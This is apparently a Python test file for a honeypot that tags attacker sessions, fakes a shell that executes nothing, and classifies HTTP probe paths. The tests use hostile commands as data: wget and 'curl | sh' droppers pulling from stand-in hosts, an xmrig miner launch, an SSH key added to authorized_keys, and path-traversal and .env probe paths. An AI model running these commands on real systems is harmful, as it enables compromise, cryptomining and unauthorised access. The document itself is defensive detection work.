from honeypot.shell import Shell
from honeypot.tagger import tag
from honeypot.web import kind


def s(logins=(), commands=()):
    return {"logins": list(logins), "commands": list(commands)}


OK = ("root", "123456", True)
BAD = ("root", "hunter2", False)


def test_tags():
    assert tag(s()) == "scanner"
    assert tag(s([BAD, BAD, BAD])) == "brute-force"
    assert tag(s([BAD, OK])) == "credential-check"
    assert tag(s([OK], ["uname -a", "nproc", "cat /proc/cpuinfo"])) == "recon"
    assert tag(s([OK], ["cd /tmp", "wget http://1.2.3.4/x.sh", "chmod +x x.sh", "./x.sh"])) == "dropper"
    assert tag(s([OK], ["curl -s http://evil/i | sh"])) == "dropper"
    assert tag(s([OK], ["./xmrig -o stratum+tcp://pool:3333"])) == "miner"
    assert tag(s([OK], ["echo ssh-rsa AAAA >> ~/.ssh/authorized_keys"])) == "persistence"
    assert tag(s([OK], ["vim notes.txt"])) == "interactive"


def test_shell_never_runs_anything_and_catches_urls():
    sh = Shell("root")
    out, urls = sh.run("cd /tmp; wget http://203.0.113.9/bins.sh; chmod 777 bins.sh; sh bins.sh")
    assert urls == ["http://203.0.113.9/bins.sh"]
    assert "unable to resolve" in out
    assert sh.cwd == "/tmp"


def test_shell_canned_and_unknown():
    sh = Shell("admin")
    assert sh.run("whoami")[0] == "admin"
    assert "command not found" in sh.run("docker ps")[0]
    assert sh.prompt.endswith("$ ")


def test_http_kinds():
    assert kind("/wp-login.php") == "wordpress"
    assert kind("/.env") == "env-leak"
    assert kind("/.git/config") == "env-leak"
    assert kind("/cgi-bin/../../bin/sh") == "exploit"
    assert kind("/") == "other"
